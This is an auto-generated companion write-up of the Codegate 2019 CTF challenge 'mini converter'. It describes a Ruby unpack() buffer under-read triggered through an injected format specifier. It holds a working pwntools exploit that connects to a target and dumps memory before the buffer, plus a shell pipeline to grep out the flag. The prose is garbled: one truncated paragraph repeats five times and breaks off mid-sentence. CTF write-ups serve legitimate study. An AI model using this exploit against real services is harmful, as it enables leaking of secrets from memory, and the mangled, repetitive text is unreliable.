# mini converter

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C82D537174708106`
> Repository: pwning/public-writeup
> Original path: codegate2019/mini_converter/readme.md
> Source: https://github.com/pwning/public-writeup/blob/f335f8e27289ab8cc74a0bb76006b4c852e37af5/codegate2019/mini_converter/readme.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** Codegate 2019
**Difficulty:** 

## Description

We are given a simple ruby script that converts between types -- hex to string, hex to integer, integer to string, etc. We quickly noticed that our input is used as part of format specifier in the argument for unpack, and found that there was a buffer under-read vulnerability in pack_unpack_internal() function in Ruby reported on Hackerone (https://hackerone.com/reports/298246). From the "string to integer" case, we could easily trigger the bug by providing a large, thus becoming negative in signed length, len value with '@' type to read memory before our buffer. Since we didn't know exactly where the flag content would appear in memory, we just looped through and see if we get anything that

## Concept

We are given a simple ruby script that converts between types -- hex to string, hex to integer, integer to string, etc. We quickly noticed that our input is used as part of format specifier in the argument for unpack, and found that there was a buffer under-read vulnerability in pack_unpack_internal() function in Ruby reported on Hackerone (https://hackerone.com/reports/298246). From the "string to integer" case, we could easily trigger the bug by providing a large, thus becoming negative in signed length, len value with '@' type to read memory before our buffer. Since we didn't know exactly where the flag content would appear in memory, we just looped through and see if we get anything that

## Objective

Reproduce the documented solution for mini converter and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- mini converter
- mini converter (command 2)
- mini converter (command 3)

## Tools

python, pwntools, strings

## Phases

### analysis: mini converter

We are given a simple ruby script that converts between types -- hex to string, hex to integer, integer to string, etc. We quickly noticed that our input is used as part of format specifier in the argument for unpack, and found that there was a buffer under-read vulnerability in pack_unpack_internal() function in Ruby reported on Hackerone (https://hackerone.com/reports/298246). From the "string to integer" case, we could easily trigger the bug by providing a large, thus becoming negative in sig

```ruby
elsif flag == 2
	    if num == 1
		    puts "string to integer"
            STDOUT.flush
            puts input.unpack("C*#{input}.length")
            STDOUT.flush
```

### analysis: mini converter (command 2)

We are given a simple ruby script that converts between types -- hex to string, hex to integer, integer to string, etc. We quickly noticed that our input is used as part of format specifier in the argument for unpack, and found that there was a buffer under-read vulnerability in pack_unpack_internal() function in Ruby reported on Hackerone (https://hackerone.com/reports/298246). From the "string to integer" case, we could easily trigger the bug by providing a large, thus becoming negative in sig

```python
#!/usr/bin/env python
from pwn import *

N = 0x100000

r = remote('{target_ip}', 12137)

r.readuntil('type exit if you want to exit')
r.sendline('@%dC%d' % ((1 << 64) - N, N))
r.readuntil('2. hex')
r.sendline('1')
r.readuntil('string to integer\n')

import sys
for _ in xrange(N / 1024):
    s = ''
    for _ in xrange(1024):
        s += chr(int(r.readuntil('\n')))
    sys.stdout.write(s)
```

### analysis: mini converter (command 3)

We are given a simple ruby script that converts between types -- hex to string, hex to integer, integer to string, etc. We quickly noticed that our input is used as part of format specifier in the argument for unpack, and found that there was a buffer under-read vulnerability in pack_unpack_internal() function in Ruby reported on Hackerone (https://hackerone.com/reports/298246). From the "string to integer" case, we could easily trigger the bug by providing a large, thus becoming negative in sig

```bash
python solve.py | strings | grep FLAG
```

## Source

- Repository: `pwning/public-writeup`
- Path: `codegate2019/mini_converter/readme.md`
- Commit: `f335f8e27289ab8cc74a0bb76006b4c852e37af5`
- URL: https://github.com/pwning/public-writeup/blob/f335f8e27289ab8cc74a0bb76006b4c852e37af5/codegate2019/mini_converter/readme.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
